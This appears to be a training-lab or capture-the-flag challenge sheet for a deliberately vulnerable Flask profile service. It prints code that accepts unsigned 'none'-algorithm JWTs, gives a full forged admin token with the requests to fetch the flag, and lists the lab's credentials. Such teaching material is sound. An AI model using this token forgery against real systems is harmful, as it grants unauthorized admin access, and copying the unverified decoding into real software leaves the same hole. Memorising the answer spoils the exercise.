# ACAP-103 — User Profile Service

**Difficulty:** 2 — Practitioner
**Type:** offensive

## Scenario

A Flask web application provides authenticated access to user profiles via JWT cookies. Two accounts exist: a regular `user` account and an `admin` account. The admin dashboard exposes a flag retrieval endpoint. A tester is given the low-privilege credentials and tasked with escalating to admin access.

## Vulnerability

The application has two compounding JWT flaws. First, tokens are issued using `algorithm='none'` with an empty secret, meaning they are unsigned:

```python
token = jwt.encode({"username": username, "role": users[username]['role']}, '', algorithm='none')
```

Second, and critically, the token is decoded with signature verification explicitly disabled on **all** endpoints — including the privileged `/gettheflag` route:

```python
payload = jwt.decode(token, options={"verify_signature": False})
```

This means any JWT — including one crafted entirely by the attacker — is accepted at face value. An attacker can construct a token with `"role": "admin"` without knowing any secret, and the server will trust it unconditionally.

## Attack Path

1. Authenticate with the known low-privilege credentials to obtain a valid cookie structure (or skip this step and craft the token directly):

   ```
   POST /login
   Content-Type: application/x-www-form-urlencoded

   username=user&password=user
   ```

2. Craft a forged JWT with `"role": "admin"` using the `none` algorithm. The token has no signature component. Base64url-encode the header and payload:

   - Header: `{"alg": "none", "typ": "JWT"}`  → `eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0`
   - Payload: `{"username": "admin", "role": "admin"}` → `eyJ1c2VybmFtZSI6ICJhZG1pbiIsICJyb2xlIjogImFkbWluIn0`
   - Signature: (empty)
   - Full token: `eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ICJhZG1pbiIsICJyb2xlIjogImFkbWluIn0.`

3. Set the forged token as the `token` cookie and request the flag endpoint:

   ```
   GET /gettheflag
   Cookie: token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ICJhZG1pbiIsICJyb2xlIjogImFkbWluIn0.
   ```

4. The server decodes the token without verifying the signature, reads `role = "admin"`, and returns the flag from the `SECRET_FLAG` environment variable.

## Flag Location

The flag is returned as the plain-text response body of `GET /gettheflag` when the request carries a cookie containing a JWT with `"role": "admin"`.

## Credentials

| Username | Password   |
|----------|------------|
| user     | user       |
| admin    | AdmAQ#DCFQ |
